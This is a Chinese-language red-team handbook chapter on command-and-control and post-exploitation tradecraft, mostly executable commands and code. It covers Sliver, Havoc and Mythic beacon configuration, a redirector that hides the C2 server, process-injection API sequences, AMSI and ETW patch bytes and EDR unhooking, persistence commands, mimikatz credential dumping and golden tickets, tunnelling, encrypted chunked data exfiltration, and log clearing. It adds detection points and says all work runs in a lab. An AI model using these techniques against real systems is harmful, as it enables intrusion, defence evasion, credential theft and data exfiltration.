# 07 C2 与后渗透手法（Tradecraft）

用途：给出信道选择、C2 profile 关键参数、注入与规避的 API 序列、持久化点、凭据与横向、外带与清理的可执行清单，每节附对应检测点。

说明：本文所有二进制均在隔离靶机执行；Android 侧只做静态与命令生成，真机调试走远端靶机。

## 0. 信道矩阵

| 信道 | 出口要求 | 延迟 | 吞吐 | 检测面 | 适用 |
|---|---|---|---|---|---|
| HTTP | 任意 80 出向 | 低 | 高 | 代理日志、UA、URI 熵、JA3 | 首选，混在业务流量 |
| HTTPS | 443 出向 | 低 | 高 | SNI/证书、JA3S、流量时序 | 需要完整性/隐蔽 |
| DNS | 53 出向（可被内 DNS 转发） | 高 | 极低 | qname 熵、TXT/NULL 记录、长度 | 只放 beacon 与短指令 |
| DoH | 443 到公共 DoH | 中 | 低 | 目标为已知 DoH IP、Content-Type | 绕 DNS 审计 |
| SMB | 445 内网可达 | 低 | 高 | 命名管道、`svcctl` | 纯内网横向 |
| WebSocket | 443 出向 + 升级 | 低 | 高 | `Upgrade` 头、长连接 | 交互式 shell |

选型顺序：先看出口（只能 443 就别想 DNS）→ 再看是否需要交互（要 shell 就别用 DNS）→ 最后看蓝队成熟度（有 JA3 库就换 CDN + 浏览器指纹）。

## 1. C2 profile 关键参数

### 1.1 Sliver

```bash
sliver > http --lhost 0.0.0.0 --lport 443 --domain cdn.acme.com --website acme   # 目的：HTTPS 监听并伪装站点
sliver > profiles new --http cdn.acme.com:443 --lhost cdn.acme.com --format shellcode --skip-symbols win-http
sliver > generate beacon --profile win-http --seconds 60 --jitter 40 --save /tmp/b.bin
sliver > dns --domains c2.acme.com --canaries 2                                   # DNS 信道，需自建权威 NS
sliver > mtls --lhost 10.10.10.99 --lport 8888
```

关键参数：`--seconds/--jitter`（信标周期与抖动百分比）、`--skip-symbols`（去符号，减体积降查杀）、`--format shellcode|exe|shared`、`--canaries`（DNS 每 N 次查询夹带一次探测）、`--domain` + `--website`（HTTP 响应伪装成正常站点）。

判据：`implants` 列表出现会话且 `last check-in` 在 2 个周期内；`--skip-symbols` 后体积应降 20% 以上，否则 profile 没生效。

### 1.2 Havoc

```yaml
# profile.yaotl 关键片段
Teamserver:
  Host: 0.0.0.0
  Port: 40056
  Build:
    Compiler64: /usr/bin/x86_64-w64-mingw32-gcc
Listeners:
  Http:
    Hosts: ["cdn.acme.com"]
    Port: 443
    HostHeader: cdn.acme.com
    UserAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    Uris: ["/api/v1/status", "/assets/app.js"]
    Injection: { Spawn64: "C:\\Windows\\System32\\notepad.exe" }
```

关键参数：`Sleep`/`Jitter`（默认 10s/30%）、`Indirect Syscall`、`Stack Spoof`、`AMSI/ETW bypass`、`Injection` 技术（`CreateThread`/`EarlyBird`/`Threadless`）。profile 里 `Uris` 必须是真实业务风格路径，`/api/v1/status` 比 `/beacon` 存活率高一个数量级。

### 1.3 Mythic（Apollo/Poseidon + HTTP profile）

| 参数 | 含义 | 建议 |
|---|---|---|
| `callback_host` | 回连域名 | CDN 域名，非 IP |
| `callback_interval` | 秒 | 60–300（长驻） |
| `callback_jitter` | % | 30–50 |
| `get_uri`/`post_uri` | 任务拉取/回传路径 | 业务化，如 `/api/feed` |
| `user_agent` | UA | 与目标环境主流浏览器一致 |
| `encrypted_exchange_check` | 密钥交换 | true |
| `AESPSK` | 预共享密钥 | 每战役独立 |
| `killdate` | 到期自毁 | 必填，防遗忘 |

判据：Mythic `Callbacks` 页面出现 `active`，且 `Sleep` 与 profile 一致；`killdate` 到期后回调消失。

## 2. 重定向器与 CDN

```nginx
# 只转发指定 URI，其余 404，隐藏真实 C2
server {
  listen 443 ssl;
  server_name cdn.acme.com;
  ssl_certificate /etc/letsencrypt/live/cdn.acme.com/fullchain.pem;
  ssl_certificate_key /etc/letsencrypt/live/cdn.acme.com/privkey.pem;
  location ~ ^/(api/v1/status|assets/app.js)$ {
    proxy_pass https://10.10.10.99:8443;
    proxy_set_header Host $host;
    proxy_ssl_server_name on;
  }
  location / { return 404; }
}
```

现状（2025）：CloudFront 已彻底封禁 Host/SNI 不一致的域前置；Azure Front Door 在特定配置下仍可出现 SNI 与 Host 不同，但需自有证书与自定义域；Fastly/Cloudflare 需企业版且多半禁用。实操上「域前置」退化为「CDN 反代 + 合法域名 + 真实证书」，靠的是 CDN IP 信誉而非头欺骗。

判据：`curl -sI https://cdn.acme.com/` 返回真实证书链且 `server:` 头与 CDN 一致；直连源站 IP 应 404 或超时。

常见坑：把源站 IP 暴露在 DNS 历史（SecurityTrails）里，等于白做；证书用 Let's Encrypt 的 90 天短周期是加分项，但 SAN 里塞多个不相关域名（`.acme.com` + `.acme-cdn.net`）会被被动 DNS 关联。

检测侧：代理日志中同一目标域名的高频固定 URI、TLS 指纹（JA3S）与浏览器不一致、证书 `issuer` 与站点类型不匹配。

## 3. Beacon 节奏与 OPSEC

1. 计算实际间隔（`jitter` 是 ±百分比，不是单向）：

```text
sleep=60s, jitter=40%  →  实际间隔 36s ~ 84s，均值 60s
24h 内约 1440 次回连，每次 ≤2KB 时日均流量 ~3MB
```

2. 长驻场景把周期拉到 300s ± 50%，并把「首次回连」放在目标时区的工作时段，避免凌晨 3 点整点上线。

3. 交互操作集中在一个窗口内完成，别让 20 次命令分散在 24 小时（`command count per check-in` 是成熟 SOC 的强特征）。

判据：从流量看，同一 JA3 的会话间隔呈均匀分布且无整点聚集；从主机看，进程 CPU/网络峰值与用户活跃时段吻合。

常见坑：`jitter=0` 的固定心跳在 NetFlow 上一眼可见；`sleep` 小于 10s 会被 NDR 的 beacon 检测直接打分；DNS 信道每次查询都带相同子域前缀，等于自报。

## 4. 注入家族：API 序列与内存特征

| 技术 | 新线程 | 内存 | 模块支撑 | 典型检测 |
|---|---|---|---|---|
| CreateRemoteThread | 是 | RWX 私有 | 无 | 线程起始地址不在模块内 |
| APC / EarlyBird | 是（队列） | RWX 私有 | 无 | `QueueUserAPC` + 挂起进程 |
| Process Hollowing | 是（恢复） | 映像替换 | 有（合法 exe） | 映像路径与磁盘不一致 |
| Doppelganging | 是 | 事务节 | 有 | `NtCreateTransaction` 链 |
| Threadless | 否 | RX 补丁 | 有 | 导出函数头被改 |

### 4.1 CreateRemoteThread

```c
h = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);            // 1 打开目标
p = VirtualAllocEx(h, NULL, len, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE); // 2 RWX
WriteProcessMemory(h, p, buf, len, NULL);                   // 3 写 shellcode
t = CreateRemoteThread(h, NULL, 0, p, NULL, 0, NULL);       // 4 起线程
WaitForSingleObject(t, INFINITE);                           // 5 等待
```

判据：Sysmon 8 出现 `SourceImage` 非系统进程、`TargetImage` 为 `explorer.exe`/`svchost.exe`，且 `StartAddress` 落在非模块区域；内存扫描看到 `PAGE_EXECUTE_READWRITE` 私有提交。

### 4.2 APC / EarlyBird

```c
CreateProcess(L"notepad.exe", NULL, ..., CREATE_SUSPENDED, ..., &pi);  // 1 挂起创建
p = VirtualAllocEx(pi.hProcess, ...); WriteProcessMemory(...);          // 2 写
QueueUserAPC((PAPCFUNC)p, pi.hThread, 0);                               // 3 排队 APC
ResumeThread(pi.hThread);                                               // 4 恢复即执行
```

判据：`CREATE_SUSPENDED` + 短时间内 `QueueUserAPC` 到新进程主线程；Sysmon 1 里父进程为 Office/浏览器却拉起 `notepad.exe`。

### 4.3 Process Hollowing

```c
CreateProcess(L"svchost.exe", ..., CREATE_SUSPENDED, ..., &pi);  // 1 合法宿主挂起
NtUnmapViewOfSection(pi.hProcess, base);                          // 2 卸载原映像
VirtualAllocEx(..., imageBase, size, ..., PAGE_EXECUTE_READWRITE);// 3 按原基址分配
WriteProcessMemory(..., headers + sections);                      // 4 写入恶意映像
SetThreadContext(pi.hThread, &ctx);                               // 5 改入口点
ResumeThread(pi.hThread);                                         // 6 恢复
```

判据：进程映像路径合法但 `GetMappedFileName` 对不上，或 PE 头与磁盘文件哈希不一致；ETW `Microsoft-Windows-Kernel-Process` 的映像加载事件缺失。

### 4.4 Process Doppelganging

```c
NtCreateTransaction(&hTx, ...);                                  // 1 事务
CreateFileTransacted(L"evil.exe", ..., &hTx, ...);                // 2 事务内写文件
NtCreateSection(&hSec, ..., hTx, ...);                            // 3 事务内建节
NtRollbackTransaction(hTx, TRUE);                                 // 4 回滚，磁盘无痕
NtCreateProcessEx(&hProc, ..., hSec, ...);                        // 5 用节建进程
NtCreateThreadEx(&hThread, ..., hProc, ...);                      // 6 起线程
```

判据：`NtCreateTransaction` 后紧跟 `NtRollbackTransaction` 且期间有可执行节创建；磁盘上找不到对应 exe。

### 4.5 Threadless Injection

```c
h = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);                  // 1 打开宿主
p = VirtualAllocEx(h, NULL, 0x1000, ..., PAGE_EXECUTE_READWRITE); // 2 写 shellcode
WriteProcessMemory(h, p, sc, len, NULL);
VirtualProtectEx(h, target_fn, 12, PAGE_EXECUTE_READWRITE, &old); // 3 改导出函数头
// 写入 jmp [rip+0] / mov rax,p / jmp rax，把调用重定向到 shellcode
```

判据：常用导出函数（如 `Sleep`、`CreateFileW` 的 prologue）首字节被改成 `E9`/`FF 25`；宿主进程无新线程但出现异常执行流。

内存特征总表：RWX 私有提交（高可疑）→ RX 但无模块支撑（中）→ 映像支撑但哈希不符（中）→ 事务节（高）。

## 5. 规避

```text
AMSI：AmsiScanBuffer 首字节改为 B8 57 00 07 80 C3（mov eax,0x80070057; ret）
      → 任何扫描都返回「无效参数」，PowerShell/.NET 加载器直接放行
ETW ：EtwEventWrite 改为 33 C0 C3（xor eax,eax; ret）→ .NET 程序集加载事件消失
```

1. Unhooking：从磁盘重读一份干净 `ntdll.dll`，覆盖被 EDR 下钩的 `.text`：

```c
h = CreateFileA("C:\\Windows\\System32\\ntdll.dll", ...);
NtCreateSection(&sec, ..., h, ...);  NtMapViewOfSection(...);   // 映射干净副本
memcpy(ntdllBase + .text offset, freshBase + .text offset, size);
```

2. Direct syscall：自己按 SSN 发 `syscall` 指令，绕过 ntdll 钩子；SSN 从 `ntdll` 导出表按函数名排序解析（Hell's Gate），被 hook 时用相邻函数 SSN ± 偏移推算（Halo's Gate）。

3. Indirect syscall：`jmp` 到 `ntdll` 内任意 `syscall; ret` gadget，使返回地址落在 `ntdll`，调用栈看起来合法。

4. Sleep mask（Ekko/Foliage）：休眠前用 `SystemFunction032`（RC4）加密自身内存，`CreateTimerQueueTimer` + `RtlCaptureContext` + `NtContinue` 链在回调中解密，内存扫描窗口内无明文。

5. 调用栈伪造：构造合成栈帧（Synthetic frames）或复制 `RtlVirtualUnwind` 元数据，让 `StackWalk` 看到的返回地址落在 `kernel32`/`kernelbase` 正常调用链上。

判据：`Get-PEHeader`/pe-sieve 报 `hooked`、`patched`、`unbacked` 三类；`ntdll` 的 `.text` 与磁盘哈希不一致即被 unhook 或下钩。

常见坑：AMSI patch 在 `amsi.dll` 被重新加载（`AmsiInitialize` 后）失效，需在每次加载器执行前重打；`EtwEventWrite` 只关用户态 ETW，ETW-TI（内核）仍能看到；间接系统调用在 CFG/CET 开启的主机上会触发 `STATUS_CONTROL_PROTECTION_FAULT`。

## 6. 持久化

| 位置 | 命令/键 | 触发 | 检测 |
|---|---|---|---|
| Run key | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Upd /d C:\p\a.exe` | 登录 | Sysmon 13、T1547.001 |
| 服务 | `sc create Upd binPath= C:\p\a.exe start= auto` | 开机 | 7045、4697 |
| 计划任务 | `schtasks /create /tn Upd /tr C:\p\a.exe /sc onlogon /ru SYSTEM` | 登录/定时 | 4698、106 |
| WMI 订阅 | `__EventFilter` + `CommandLineEventConsumer` | 事件 | 19/20/21、4104 |
| COM 劫持 | `HKCU\Software\Classes\CLSID\{...}\InprocServer32` | 进程加载 | Sysmon 13、7 |
| systemd | `~/.config/systemd/user/x.service` + `enable --now` | 登录 | auditd、`systemctl` 日志 |
| cron | `@reboot /tmp/a` | 开机 | `/var/log/cron`、auditd |
| ld.so.preload | `echo /tmp/x.so > /etc/ld.so.preload` | 任意进程 | 文件完整性、`ldd` 异常 |
| Android | AccessibilityService + JobScheduler(`setPersisted`) + `BOOT_COMPLETED` | 系统事件 | `dumpsys accessibility`、`jobscheduler` |

```bash
# WMI 永久订阅（PowerShell，靶机执行）
$f = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='u';EventNamespace='root\cimv2';QueryLanguage='WQL';Query='SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA "Win32_PerfFormattedData_PerfOS_System"'}
$c = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='u';CommandLineTemplate='C:\p\a.exe'}
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$f;Consumer=$c}
```

```bash
# Linux 用户级 systemd，无需 root
mkdir -p ~/.config/systemd/user && printf '[Service]\nExecStart=/tmp/.a\nRestart=always\n[Install]\nWantedBy=default.target\n' > ~/.config/systemd/user/upd.service
systemctl --user enable --now upd.service
```

```xml
<!-- Android：无障碍服务声明 + 引导用户开启 -->
<service android:name=".Acc" android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
         android:exported="true"><intent-filter><action android:name="android.accessibilityservice.AccessibilityService"/></intent-filter>
  <meta-data android:name="android.accessibilityservice" android:resource="@xml/acc_cfg"/></service>
```

判据：重启后进程仍在且父进程为 `services.exe`/`systemd`；`schtasks /query /tn Upd` 有下次运行时间；Android `dumpsys accessibility` 列出该服务为 enabled。

常见坑：`HKCU` Run key 在 UAC 提权进程里写的是管理员配置单元，普通用户登录不触发；WMI 订阅在 `root\subscription` 需管理员，且 `scrcons.exe` 会产生明显父进程异常；`ld.so.preload` 对静态编译程序无效。

## 7. 凭据与横向

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords          // 明文/哈希/NTLM
mimikatz # sekurlsa::ekeys                   // AES 密钥（PtH 被禁时用）
mimikatz # lsadump::sam                      // 本地 SAM
mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt
mimikatz # kerberos::golden /user:administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:<hash> /ptt
mimikatz # dpapi::masterkey /in:%APPDATA%\Microsoft\Protect\<SID>\<guid> /rpc
```

```bash
# Ligolo-ng 建隧道（跨网段）
./proxy -selfcert -laddr 0.0.0.0:11601
./agent -connect 10.10.10.99:11601 -ignore-cert
# ligolo: interface_create --name ligolo
#         route_add --name ligolo --route 172.16.5.0/24
#         tunnel_start --tun ligolo
```

判据：`sekurlsa::logonpasswords` 出 `NTLM` 与 `SHA1` 双字段；`kerberos::golden /ptt` 后 `klist` 出现自签 TGT 且 `dir \\dc\c$` 通。

常见坑：Windows 10 1809+ 需关 `RunAsPPL` 才能读 LSASS（否则 `ERROR kuhl_m_sekurlsa_acquireLSA`）；Credential Guard 开启时 `logonpasswords` 只有空值，改打 `ekeys` + `dpapi`。

## 8. 数据打包与外带

1. 打包：先 `tar` 再 `AES-256-GCM`，密钥走 C2 会话密钥派生，禁止硬编码。

```bash
tar czf - /data/target | openssl enc -aes-256-gcm -pbkdf2 -pass pass:"$K" -out /tmp/p.bin
split -b 4M /tmp/p.bin /tmp/chunk_        # 目的：分块，单块不超 4MB
```

2. 编码：base64 或 base32（DNS 信道用 base32，避免 `+`/`/`）；每块带 `seq/total/sha256` 头，便于断点续传与校验。

```bash
for f in /tmp/chunk_*; do base64 -w0 "$f" > "$f.b64"; done
sha256sum /tmp/chunk_* | tee /tmp/manifest.txt
```

3. 信道选择：小文件走 DNS TXT（每查询 ≤200 字节有效载荷，限速 1 QPS）；大文件走 HTTPS 分块 POST 到 CDN 域名；内网大流量走 SMB 管理共享后本地打包。

判据：接收端 `sha256sum -c manifest.txt` 全 OK；分块序号无缺口。

常见坑：DNS 信道的子域长度超过 63 字节会被截断；GCM 的 nonce 复用等于密钥泄露；base64 后体积膨胀 33%，4MB 块变 5.4MB，隧道 MTU 小的链路要再降。

## 9. 清理与痕迹控制

```text
wevtutil cl Security            // 会留 1102，等于自报，慎用
wevtutil cl Microsoft-Windows-Sysmon/Operational
schtasks /delete /tn Upd /f
sc delete Upd
reg delete HKCU\...\Run /v Upd /f
Get-WmiObject -Namespace root\subscription -Class __EventFilter | Remove-WmiObject
```

1. 删文件用 `cipher /w:C:\path` 覆写；时间戳用 `SetFileTime` 对齐同目录正常文件。
2. 恢复被 patch 的 `amsi.dll`/`ntdll` 内存（重载 DLL 或重启宿主进程）。
3. Android 侧：`pm uninstall`、清除 `jobscheduler` 任务、`settings put secure enabled_accessibility_services ""`。
4. 退出前吊销创建的 token/密钥（云侧 `DeleteAccessKey`），避免长期可用凭据残留。

判据：`Get-WinEvent -ListLog * | Where RecordCount -gt 0` 里无新增异常日志源；`schtasks /query`、`sc query`、Run key 均无残留项。

常见坑：清 Security 日志本身是高危事件（1102/104），成熟 SOC 会直接告警；Prefetch/Amcache/ShimCache 不随文件删除消失，取证仍可还原执行痕迹。

## 10. 检测点汇总

| 手法 | 事件/遥测 | 判据 |
|---|---|---|
| CreateRemoteThread | Sysmon 8 | 跨进程 + 起始地址无模块 |
| APC/EarlyBird | Sysmon 1/8 | 挂起创建 + 短时恢复 |
| Hollowing | Sysmon 1/7、ETW 映像 | 映像哈希与磁盘不符 |
| Doppelganging | ETW 文件/节 | 事务回滚后仍有映像 |
| Threadless | 内存扫描 | 导出函数 prologue 被改 |
| AMSI patch | 4104、EDR 内存 | `amsi.dll` 页被改可写 |
| ETW patch | ETW 自身 | `EtwEventWrite` 首字节非原值 |
| Run key | Sysmon 13、4698 | 指向 `Temp`/`ProgramData` |
| 服务 | 7045 | 二进制在用户可写目录 |
| WMI 订阅 | 19/20/21 | `scrcons.exe` 父进程异常 |
| DNS 隧道 | Zeek dns | qname 熵高、TXT 高频 |
| 外带 | 代理/NetFlow | 固定块大小 + 固定间隔上行 |
| 清日志 | 1102/104 | 直接高危 |
